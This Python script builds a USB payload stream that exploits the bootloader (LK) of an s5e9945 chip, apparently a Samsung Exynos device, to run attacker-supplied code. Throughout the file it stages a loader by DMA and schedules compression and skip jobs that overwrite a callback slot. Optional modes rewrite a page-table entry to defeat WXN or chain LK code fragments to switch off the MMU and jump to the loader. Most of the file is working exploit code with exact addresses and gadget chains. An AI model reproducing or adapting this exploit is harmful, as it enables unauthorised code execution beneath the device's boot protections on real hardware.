#!/usr/bin/env python3
"""Build the s5e9945 static-NC staged takeover stream.

USB DMA stages the loader and bundle directly into the high-RAM static staging
window at ``0x880010000`` (mapped Normal Non-cacheable, RW, executable by LK
EL1 page table flags 0x701).  The loader is linked at ``0x880010100`` (page
offset 0x100); the bundle is placed at ``0x880020000`` (+0x10000).  This
avoids writes to LK text/page tables and needs no cache maintenance.

The CD v3_smp worker stream only needs to advance its accumulated total to the
BSS callback slot and overwrite that slot with the loader address:

  1. 13 compact LZ4 jobs fill ``0xc8000000..0xdec00000`` (all last=0).
  2. skip 0: ``0xdec00000 -> 0xed312000`` via PARAM (0xe712000 bytes),
     bypassing the ``e0000000`` hole and Teegris reservation.
  3. skip 1: ``0xed312000 -> 0xf4f318f8`` via PARAM (0x7c1f8f8 bytes),
     bypassing the LK text/RO regions without writing main RAM.
  4. mode-0 BOOT trigger writes 8 bytes (loader address ``0x880010100``) to
     ``0xf4f318f8``.  The worker reloads the callback from BSS and calls the
     staged loader directly.

All jobs have ``last=0`` so no original flash completion path is invoked.
The two skip jobs consume parallel-ring slots 0 and 1 only; both parallel
copy destinations stay below ``0xe0000000`` and all skip source reads stay
below ``0xb00000000``.

With ``--stage-readonly`` an extra PARAM skip stops at the 2 MiB L2 block
descriptor for the staging window (0xf4a44000), a mode-0 BOOT job rewrites it
from 0x880000701 (EL1 RW) to 0x880000781 (EL1 RO), and a third skip carries
on to the callback slot.  A read-only mapping is executable even when
SCTLR_EL1.WXN forces writable mappings to XN; the sequence adds one skip and
one 8-byte write job.
"""
import argparse
import hashlib
import json
import struct
import sys
from pathlib import Path

import lz4.block

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
import offsets  # noqa: E402

DEST_BASE = 0xC8000000
LK_BASE = 0xF4800000
LK_SIZE = 0x400000
MAX_JOB_OUT = 0x1E00000          # worker bound: arg1 < 0x1e00001
CHUNK = 0x20000
BLOCK = 0x100000

STAGE_ADDR = offsets.STAGE_ADDRESS
STAGE_DECLARE_SIZE = offsets.STAGE_DECLARE_SIZE
STAGE_TRANSFER_SIZE = offsets.STAGE_TRANSFER_SIZE
CODE_OFF = offsets.CODE_OFF
PRE_SKIP_TOTAL = offsets.SKIP_PRE_TOTAL
SKIP_TARGET = offsets.SKIP_TARGET_ADDRESS
SKIP_STAGE_SIZE = offsets.SKIP_STAGE_SIZE
SKIP_PARTITION = offsets.SKIP_PARTITION
PARALLEL_BASE = offsets.SKIP_BUFFER_BASE
PARALLEL_SLOT = offsets.PAR_SLOT
HIGH_RAM_END = 0xB00000000
LOW_RAM_HOLE = 0xE0000000

BUNDLE_ADDR = offsets.BUNDLE_ADDRESS
LOADER_ADDR = offsets.CODE_ADDR
CALLBACK_SLOT = offsets.CALLBACK_SLOT
TRIGGER_LENGTH = 8
LOADER_OFFSET = LOADER_ADDR - STAGE_ADDR
BUNDLE_OFFSET = BUNDLE_ADDR - STAGE_ADDR

# mmu_map_cpdn maps 0x880000000..0x881ffffff with the 2 MiB block descriptor
# 0x880000701 (AP=00, EL1 RW, PXN=UXN=0) at table index
# (0x880010000 >> 21) = 0x4400: 0xf4a22000 + 0x4400*8 = 0xf4a44000.
# Setting AP[2] (bit 7) makes the page EL1 read-only, so WXN cannot force it
# XN; all other attributes stay unchanged.
STAGE_PTE_SLOT = 0xF4A44000
STAGE_PTE_RW = 0x880000701
STAGE_PTE_RO = 0x880000781
STAGE_PTE_LENGTH = 8

# Read/DMA landing probe: leave the original v3_smp getter in the callback
# slot, point the descriptor-pointer slot at a fake 0x40-byte descriptor
# staged at 0x880010000, and let the getter return the qword at +0x20.
# If the staging DMA landed, the getter returns STAGE_ADDR (the clean
# static-buffer branch); otherwise the zeroed/absent stage returns 0, which
# is the worker's hardware reset path.
ORIGINAL_GETTER = 0xF486E238
ORIGINAL_COMPANION = 0xF486E0EC
READ_PROBE_LENGTH = 0x20
READ_PROBE_CANARY = STAGE_ADDR
READ_PROBE_BLOCK = struct.pack("<QQQQ", ORIGINAL_GETTER,
                               ORIGINAL_COMPANION, 0, READ_PROBE_CANARY)

# LK-text context-restore chain (--lk-chain):
#
#   0xf49488e0  context restore: sp=x0; load ELR/SPSR from [x0+0x100/+0x108];
#               restore x0..x29, x30, sp from [x0+0..0xf8]; x0=-1; eret
#   0xf4830330  movable-x0 bridge: mov x0, x23; br x9 (x30 preserved)
#   0xf48283dc  dsb ishst; tlbi vmalle1is; dsb ish; ret
#   0xf48283f8  ic iallu; isb; ret
#   0xf48cce2c  b . (park after loader returns)
#
# P0 runs TLBI then returns through the bridge to the restore trampoline with
# P1 in x23; P1 runs the I-cache invalidate and bridges to P2; P2 erets to the
# loader at 0x880010100 with SP in the zero-filled low-RAM window.  The
# read-only PTE write + TLBI handles both SCTLR_EL1.WXN=1 and a stale TLB
# entry from the original RW PXN=0 mapping without reading or rewriting SCTLR.
CONTEXT_RESTORE = 0xF49488E0
LK_X0_BRIDGE = 0xF4830330
TLBI_VMALLE1IS_HELPER = 0xF48283DC
IC_IALLU_HELPER = 0xF48283F8
LK_PARK_LOOP = 0xF48CCE2C
LK_CHAIN_CONTEXT_SIZE = 0x110
LK_CHAIN_CONTEXT_OFFSETS = (0x8000, 0x9000, 0xA000)
LK_CHAIN_CONTEXT_ADDRS = tuple(STAGE_ADDR + off
                               for off in LK_CHAIN_CONTEXT_OFFSETS)
LK_CHAIN_STACK = 0xC8800000
LK_CHAIN_SPSR = 0x3C5
LK_CHAIN_TRIGGER_LENGTH = 0x20
# No-PTE chain: the L2 page-table page 0xf4a44000 is mapped EL1 read-only
# by LK's own mmu init (flags 0x200000000007c5, PXN=1), so a worker write
# there faults before the trigger.  Instead invalidate I-cache, call LK's
# mmu_disable helper (clears SCTLR_EL1.M/C) and run the loader with the MMU
# off (LK/high RAM are identity-mapped), bypassing WXN/TLB/page permissions.
MMU_DISABLE = 0xF48289E4
LK_CHAIN_MMU_OFF_CONTEXT_OFFSETS = (0x8000, 0x9000)
LK_CHAIN_MMU_OFF_CONTEXT_ADDRS = tuple(
    STAGE_ADDR + off for off in LK_CHAIN_MMU_OFF_CONTEXT_OFFSETS)


def encode_lz4_job(data, last):
    """Encode one compressed-mode CD v3_smp job stream.

    Block format:
      * header bit31 set: raw block, header = 0x80000000 | output_len
      * header bit31 clear: LZ4 block, header = compressed_len
    Non-last jobs must be 1 MiB aligned.  This schedule uses last=0 only.
    """
    total = len(data)
    if total <= 0 or total >= MAX_JOB_OUT + 1:
        raise ValueError(f"job output {total:#x} outside worker bounds")
    if not last and total % BLOCK:
        raise ValueError("non-last linear job must be 1 MiB aligned")
    out = bytearray()
    pos = 0
    while pos < total:
        capacity = min(BLOCK, total - pos)
        block = data[pos:pos + capacity]
        comp = lz4.block.compress(block, store_size=False)
        if len(comp) < capacity and len(comp) <= BLOCK:
            out += struct.pack("<I", len(comp))
            out += comp
        else:
            out += struct.pack("<I", 0x80000000 | capacity)
            out += block
        pos += capacity
    return bytes(out)


def pad_usb_chunk(data):
    declared = (len(data) + CHUNK - 1) & ~(CHUNK - 1)
    return bytes(data) + bytes(declared - len(data)), declared


class PayloadStream:
    def __init__(self, lk_path, loader_path, bundle_path,
                 callback_value=None, readonly_stage=False,
                 read_probe=False, read_probe_canary=READ_PROBE_CANARY,
                 lk_chain=False, lk_chain_mmu_off=False):
        if lk_chain and lk_chain_mmu_off:
            raise ValueError("lk_chain and lk_chain_mmu_off are exclusive")
        if (lk_chain or lk_chain_mmu_off) and readonly_stage:
            raise ValueError("chain modes are exclusive with readonly_stage")
        if readonly_stage and read_probe:
            raise ValueError("readonly_stage and read_probe are exclusive")
        if (lk_chain or lk_chain_mmu_off) and read_probe:
            raise ValueError("lk_chain and read_probe are exclusive")
        if (lk_chain or lk_chain_mmu_off) and callback_value is not None:
            raise ValueError("lk_chain and callback_value are exclusive")
        read_probe_canary = int(read_probe_canary)
        if not 0 <= read_probe_canary <= 0xFFFFFFFFFFFFFFFF:
            raise ValueError("read-probe canary is not a u64")
        self.lk = Path(lk_path).read_bytes()
        self.loader = Path(loader_path).read_bytes()
        self.bundle = Path(bundle_path).read_bytes()
        self.callback_value = (LOADER_ADDR if callback_value is None
                               else int(callback_value))
        self.lk_chain_mmu_off = bool(lk_chain_mmu_off)
        self.lk_chain = bool(lk_chain) or self.lk_chain_mmu_off
        self.readonly_stage = (bool(readonly_stage) or
                               (self.lk_chain and not self.lk_chain_mmu_off))
        self.read_probe = bool(read_probe)
        self.read_probe_canary = read_probe_canary
        if len(self.lk) != LK_SIZE:
            raise ValueError("LK slice must be 4 MiB")
        if not self.loader or len(self.loader) > offsets.CODE_MAX:
            raise ValueError("loader size exceeds CODE_MAX")
        if len(self.bundle) > offsets.BUNDLE_CAPACITY:
            raise ValueError("bundle exceeds BUNDLE_CAPACITY")
        if STAGE_ADDR != 0x880010000:
            raise ValueError("unexpected static staging base")
        if STAGE_TRANSFER_SIZE % CHUNK:
            raise ValueError("static staging transfer not chunk aligned")
        rounded = (STAGE_DECLARE_SIZE + CHUNK - 1) & -(CHUNK)
        if rounded != STAGE_TRANSFER_SIZE:
            raise ValueError("static staging transfer size mismatch")
        if STAGE_DECLARE_SIZE < 0x2000001:
            raise ValueError("declared size does not select static staging")
        if LOADER_ADDR != STAGE_ADDR + CODE_OFF or CODE_OFF != 0x100:
            raise ValueError("loader must keep page offset 0x100")
        if LOADER_ADDR != offsets.STAGE_ADDRESS + offsets.CODE_OFF:
            raise ValueError("loader address/offset mismatch")
        if LOADER_OFFSET + len(self.loader) > BUNDLE_OFFSET:
            raise ValueError("loader overlaps staged bundle")
        if self.lk_chain:
            offsets_used = (LK_CHAIN_MMU_OFF_CONTEXT_OFFSETS
                            if self.lk_chain_mmu_off else
                            LK_CHAIN_CONTEXT_OFFSETS)
            first_context = offsets_used[0]
            last_context = offsets_used[-1] + LK_CHAIN_CONTEXT_SIZE
            if LOADER_OFFSET + len(self.loader) > first_context:
                raise ValueError("loader overlaps LK-chain contexts")
            if last_context > BUNDLE_OFFSET:
                raise ValueError("LK-chain contexts overlap staged bundle")
        if BUNDLE_OFFSET < LOADER_OFFSET + len(self.loader):
            raise ValueError("invalid static staging layout")
        if BUNDLE_OFFSET + len(self.bundle) > STAGE_TRANSFER_SIZE:
            raise ValueError("bundle exceeds static staging transfer")
        if LOADER_ADDR + len(self.loader) > offsets.STAGE_ADDRESS + \
                offsets.STAGE_TRANSFER_SIZE:
            raise ValueError("loader exceeds static staging transfer")

        self.pre_total = PRE_SKIP_TOTAL
        self.skip1_target = SKIP_TARGET
        self.skip1_len = offsets.SKIP_LENGTH
        self.total = CALLBACK_SLOT - DEST_BASE
        if self.readonly_stage:
            self.skip_lengths = [
                self.skip1_len,
                STAGE_PTE_SLOT - SKIP_TARGET,
                CALLBACK_SLOT - (STAGE_PTE_SLOT + STAGE_PTE_LENGTH),
            ]
            self.skip_addresses = [
                (DEST_BASE + self.pre_total, SKIP_TARGET),
                (SKIP_TARGET, STAGE_PTE_SLOT),
                (STAGE_PTE_SLOT + STAGE_PTE_LENGTH, CALLBACK_SLOT),
            ]
        else:
            self.skip_lengths = [
                self.skip1_len,
                CALLBACK_SLOT - self.skip1_target,
            ]
            self.skip_addresses = [
                (DEST_BASE + self.pre_total, SKIP_TARGET),
                (SKIP_TARGET, CALLBACK_SLOT),
            ]
        if self.pre_total % BLOCK:
            raise ValueError("pre-skip total must be 1 MiB aligned")
        if any(length <= 0 for length in self.skip_lengths):
            raise ValueError("non-positive skip length")
        if not (self.pre_total < self.skip1_target < CALLBACK_SLOT):
            raise ValueError("invalid skip schedule")
        if self.readonly_stage and not (
                self.skip1_target < STAGE_PTE_SLOT < CALLBACK_SLOT):
            raise ValueError("invalid page-table slot")
        for (start, end), length in zip(self.skip_addresses,
                                        self.skip_lengths):
            if start + length != end:
                raise ValueError("skip target mismatch")

        self.parallel_slots = [
            (PARALLEL_BASE + index * PARALLEL_SLOT, length)
            for index, length in enumerate(self.skip_lengths)
        ]
        for index, (base, length) in enumerate(self.parallel_slots):
            if base + length >= LOW_RAM_HOLE:
                raise ValueError(
                    f"skip {index} parallel copy crosses 0xe0000000")
            if base + length >= 0xF4800000:
                raise ValueError(f"skip {index} parallel copy enters LK")
            # Mode-0 sub2 can hand the worker any of four 32 MiB ring slots;
            # require the worst case to stay inside mapped high DRAM.
            for slot in range(4):
                src = offsets.IN_BASE + slot * offsets.IN_SLOT
                if src + length >= HIGH_RAM_END:
                    raise ValueError(
                        f"skip {index} source {slot} leaves high RAM")
        self._encoded = {}
        self._stage_data = None

    def stage_payload(self):
        if self._stage_data is None:
            buf = bytearray(STAGE_TRANSFER_SIZE)
            buf[LOADER_OFFSET:LOADER_OFFSET + len(self.loader)] = self.loader
            buf[BUNDLE_OFFSET:BUNDLE_OFFSET + len(self.bundle)] = self.bundle
            if self.read_probe:
                if 0x20 + 8 > LOADER_OFFSET:
                    raise ValueError("read-probe descriptor overlaps loader")
                struct.pack_into("<Q", buf, 0x20, self.read_probe_canary)
            if self.lk_chain and self.lk_chain_mmu_off:
                ctx_offs = LK_CHAIN_MMU_OFF_CONTEXT_OFFSETS
                ctx_addrs = LK_CHAIN_MMU_OFF_CONTEXT_ADDRS
                for index, (off, addr) in enumerate(zip(ctx_offs, ctx_addrs)):
                    if index == 0:
                        next_addr = ctx_addrs[1]
                        elr = IC_IALLU_HELPER
                        x30 = LK_X0_BRIDGE
                        x9 = CONTEXT_RESTORE
                    else:
                        next_addr = LOADER_ADDR
                        elr = MMU_DISABLE
                        x30 = LK_X0_BRIDGE
                        x9 = LOADER_ADDR
                    context = bytearray(LK_CHAIN_CONTEXT_SIZE)
                    struct.pack_into("<Q", context, 0x48, x9)
                    struct.pack_into("<Q", context, 0xB8, next_addr)
                    struct.pack_into("<Q", context, 0xF0, x30)
                    struct.pack_into("<Q", context, 0xF8, LK_CHAIN_STACK)
                    struct.pack_into("<Q", context, 0x100, elr)
                    struct.pack_into("<Q", context, 0x108, LK_CHAIN_SPSR)
                    buf[off:off + LK_CHAIN_CONTEXT_SIZE] = context
            elif self.lk_chain:
                for index, (off, addr) in enumerate(zip(
                        LK_CHAIN_CONTEXT_OFFSETS,
                        LK_CHAIN_CONTEXT_ADDRS)):
                    if index + 1 < len(LK_CHAIN_CONTEXT_ADDRS):
                        next_addr = LK_CHAIN_CONTEXT_ADDRS[index + 1]
                        elr = (TLBI_VMALLE1IS_HELPER if index == 0
                               else IC_IALLU_HELPER)
                        x30 = LK_X0_BRIDGE
                    else:
                        next_addr = 0
                        elr = LOADER_ADDR
                        x30 = LK_PARK_LOOP
                    context = bytearray(LK_CHAIN_CONTEXT_SIZE)
                    struct.pack_into("<Q", context, 0x48, CONTEXT_RESTORE)
                    struct.pack_into("<Q", context, 0xB8, next_addr)
                    struct.pack_into("<Q", context, 0xF0, x30)
                    struct.pack_into("<Q", context, 0xF8, LK_CHAIN_STACK)
                    struct.pack_into("<Q", context, 0x100, elr)
                    struct.pack_into("<Q", context, 0x108, LK_CHAIN_SPSR)
                    buf[off:off + LK_CHAIN_CONTEXT_SIZE] = context
            self._stage_data = bytes(buf)
        return self._stage_data

    def read_probe_block(self):
        return struct.pack("<QQQQ", ORIGINAL_GETTER, ORIGINAL_COMPANION, 0,
                           self.read_probe_canary)

    def lk_chain_block(self):
        first = (LK_CHAIN_MMU_OFF_CONTEXT_ADDRS[0]
                 if self.lk_chain_mmu_off else LK_CHAIN_CONTEXT_ADDRS[0])
        return struct.pack("<QQQQ", CONTEXT_RESTORE, ORIGINAL_COMPANION, 0,
                           first)

    def jobs(self):
        out = []
        index = 0
        off = 0
        while off < self.pre_total:
            length = min(MAX_JOB_OUT, self.pre_total - off)
            if length % BLOCK:
                raise ValueError("pre-skip job is not 1 MiB aligned")
            index += 1
            out.append({
                "index": index, "kind": "linear", "mode": 5,
                "partition": "BOOT", "data": "zeros",
                "offset": off, "length": length,
                "addr": DEST_BASE + off, "last": 0,
            })
            off += length

        def add_skip(length, start):
            nonlocal index
            index += 1
            out.append({
                "index": index, "kind": "skip", "mode": 0,
                "partition": SKIP_PARTITION, "offset": start - DEST_BASE,
                "length": length, "addr": start, "last": 0,
                "stage_size": SKIP_STAGE_SIZE,
            })

        if self.readonly_stage:
            add_skip(self.skip_lengths[0], self.skip_addresses[0][0])
            add_skip(self.skip_lengths[1], self.skip_addresses[1][0])
            index += 1
            out.append({
                "index": index, "kind": "pagetable", "mode": 0,
                "partition": "BOOT", "data": "page_table",
                "offset": STAGE_PTE_SLOT - DEST_BASE,
                "length": STAGE_PTE_LENGTH, "addr": STAGE_PTE_SLOT,
                "last": 0, "stage_size": SKIP_STAGE_SIZE,
            })
            add_skip(self.skip_lengths[2], self.skip_addresses[2][0])
        else:
            add_skip(self.skip_lengths[0], self.skip_addresses[0][0])
            add_skip(self.skip_lengths[1], self.skip_addresses[1][0])

        index += 1
        if self.lk_chain:
            trigger_length = LK_CHAIN_TRIGGER_LENGTH
            trigger_data = "lk_chain"
        elif self.read_probe:
            trigger_length = READ_PROBE_LENGTH
            trigger_data = "read_probe"
        else:
            trigger_length = TRIGGER_LENGTH
            trigger_data = "callback"
        out.append({
            "index": index, "kind": "trigger", "mode": 0,
            "partition": "BOOT", "data": trigger_data,
            "offset": CALLBACK_SLOT - DEST_BASE,
            "length": trigger_length, "addr": CALLBACK_SLOT, "last": 0,
            "stage_size": SKIP_STAGE_SIZE,
        })
        return out

    def job_data(self, job):
        if job["kind"] == "linear":
            if job["data"] == "zeros":
                return bytes(job["length"])
            raise ValueError(f"unknown linear data source {job['data']!r}")
        if job["kind"] == "trigger":
            if job["data"] == "lk_chain":
                raw = self.lk_chain_block()
            elif job["data"] == "read_probe":
                raw = self.read_probe_block()
            elif job["data"] == "callback":
                raw = struct.pack("<Q", self.callback_value)
            else:
                raise ValueError(f"unknown trigger data {job['data']!r}")
            return raw + bytes(job["stage_size"] - len(raw))
        if job["kind"] == "pagetable":
            raw = struct.pack("<Q", STAGE_PTE_RO)
            return raw + bytes(job["stage_size"] - len(raw))
        if job["kind"] == "skip":
            return bytes(job["stage_size"])
        raise ValueError(f"unknown job kind {job['kind']!r}")

    def encode_job(self, job):
        key = job["index"]
        cached = self._encoded.get(key)
        if cached is not None:
            return cached
        if job["mode"] == 0:
            stage = self.job_data(job)
            if len(stage) != job["stage_size"]:
                raise ValueError("mode-0 stage size mismatch")
            result = {"stage_data": stage, "declared": len(stage)}
        else:
            raw = self.job_data(job)
            if len(raw) != job["length"]:
                raise ValueError("linear payload length mismatch")
            stream = encode_lz4_job(raw, job["last"])
            payload, declared = pad_usb_chunk(stream)
            if declared >= 0x2000001:
                raise ValueError(
                    f"job {key} payload exceeds ring slot selector")
            result = {
                "payload": payload, "declared": declared,
                "stream_size": len(stream),
                "blocks": (job["length"] + BLOCK - 1) // BLOCK,
            }
        self._encoded[key] = result
        return result

    def manifest(self):
        jobs = []
        for job in self.jobs():
            item = dict(job)
            enc = self.encode_job(item)
            if item["mode"] == 5:
                item["stream_size"] = enc["stream_size"]
                item["declared_size"] = enc["declared"]
                item["blocks"] = enc["blocks"]
            else:
                item["declared_size"] = enc["declared"]
            jobs.append(item)
        skip_meta = []
        for index, ((base, length), (start, end)) in enumerate(
                zip(self.parallel_slots, self.skip_addresses)):
            skip_meta.append({
                "slot": index, "partition": SKIP_PARTITION,
                "from_addr": start, "to_addr": end, "length": length,
                "copy_dst_base": base, "copy_dst_end": base + length,
                "stage_size": SKIP_STAGE_SIZE,
            })
        return {
            "dest_base": DEST_BASE,
            "stage_readonly": self.readonly_stage,
            "read_probe": self.read_probe,
            "lk_chain": self.lk_chain,
            "lk_chain_mmu_off": self.lk_chain_mmu_off,
            "lk_chain_contexts": ((
                [addr for addr in (LK_CHAIN_MMU_OFF_CONTEXT_ADDRS
                                   if self.lk_chain_mmu_off
                                   else LK_CHAIN_CONTEXT_ADDRS)])
                if self.lk_chain else None),
            "lk_chain_stack": LK_CHAIN_STACK if self.lk_chain else None,
            "total_length": self.total,
            "lk_base": LK_BASE,
            "lk_sha256": hashlib.sha256(self.lk).hexdigest(),
            "stage_addr": STAGE_ADDR,
            "stage_declare_size": STAGE_DECLARE_SIZE,
            "stage_transfer_size": STAGE_TRANSFER_SIZE,
            "stage_loader_offset": LOADER_OFFSET,
            "stage_bundle_offset": BUNDLE_OFFSET,
            "stage_loader_size": len(self.loader),
            "stage_sha256": hashlib.sha256(self.stage_payload()).hexdigest(),
            "loader_addr": LOADER_ADDR,
            "loader_size": len(self.loader),
            "loader_sha256": hashlib.sha256(self.loader).hexdigest(),
            "callback_slot": CALLBACK_SLOT,
            "callback_value": self.callback_value,
            "trigger_length": (LK_CHAIN_TRIGGER_LENGTH if self.lk_chain
                               else READ_PROBE_LENGTH if self.read_probe
                               else TRIGGER_LENGTH),
            "read_probe_canary": (self.read_probe_canary if self.read_probe
                                  else None),
            "bundle_addr": BUNDLE_ADDR,
            "bundle_size": len(self.bundle),
            "bundle_sha256": hashlib.sha256(self.bundle).hexdigest(),
            "skips": skip_meta,
            "jobs": jobs,
        }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--lk", type=Path, required=True)
    ap.add_argument("--loader", type=Path, required=True)
    ap.add_argument("--bundle", type=Path, required=True)
    ap.add_argument("--manifest", type=Path)
    ap.add_argument("--callback-address", type=lambda s: int(s, 0),
                    help="diagnostic override of the trigger callback target")
    ap.add_argument("--stage-readonly", action="store_true",
                    help="rewrite the staging page's L2 descriptor to EL1 RO "
                         "before triggering (defeats SCTLR_EL1.WXN)")
    ap.add_argument("--read-probe", action="store_true",
                    help="stage a fake descriptor and trigger the original "
                         "getter against 0x880010000 (DMA landing test)")
    ap.add_argument("--read-probe-canary", type=lambda s: int(s, 0),
                    default=READ_PROBE_CANARY,
                    help="override the read-probe descriptor canary")
    ap.add_argument("--lk-chain", action="store_true",
                    help="RO-PTE stream whose trigger enters the LK-text "
                         "context-restore/TLBI/I-cache chain and erets to "
                         "the staged loader")
    ap.add_argument("--lk-chain-mmu-off", action="store_true",
                    help="no-PTE LK chain: I-cache invalidate, mmu_disable "
                         "helper, then jump to the staged loader with the "
                         "MMU off (bypasses read-only page-table write)")
    a = ap.parse_args()
    chain = a.lk_chain or a.lk_chain_mmu_off
    if a.lk_chain and a.lk_chain_mmu_off:
        ap.error("--lk-chain and --lk-chain-mmu-off are mutually exclusive")
    if a.stage_readonly and a.read_probe:
        ap.error("--stage-readonly and --read-probe are mutually exclusive")
    if chain and a.read_probe:
        ap.error("--lk-chain and --read-probe are mutually exclusive")
    if chain and a.callback_address is not None:
        ap.error("--lk-chain and --callback-address are mutually exclusive")
    if a.read_probe and a.callback_address is not None:
        ap.error("--read-probe and --callback-address are mutually exclusive")
    if not a.read_probe and a.read_probe_canary != READ_PROBE_CANARY:
        ap.error("--read-probe-canary requires --read-probe")
    stream = PayloadStream(a.lk, a.loader, a.bundle,
                           callback_value=a.callback_address,
                           readonly_stage=a.stage_readonly,
                           read_probe=a.read_probe,
                           read_probe_canary=a.read_probe_canary,
                           lk_chain=a.lk_chain,
                           lk_chain_mmu_off=a.lk_chain_mmu_off)
    manifest = stream.manifest()
    text = json.dumps(manifest, indent=2) + "\n"
    if a.manifest:
        a.manifest.write_text(text)
    print(f"total={manifest['total_length']:#x} jobs={len(manifest['jobs'])} "
          f"stage={manifest['stage_addr']:#x}+"
          f"{manifest['stage_transfer_size']:#x} "
          f"loader={manifest['loader_addr']:#x}+{manifest['loader_size']:#x} "
          f"bundle={manifest['bundle_addr']:#x}+{manifest['bundle_size']:#x} "
          f"callback={manifest['callback_slot']:#x}<-"
          f"{manifest['callback_value']:#x} "
          f"skips={len(manifest['skips'])} lk_chain={a.lk_chain or a.lk_chain_mmu_off} "
          f"lk_chain_mmu_off={a.lk_chain_mmu_off}")


if __name__ == "__main__":
    main()
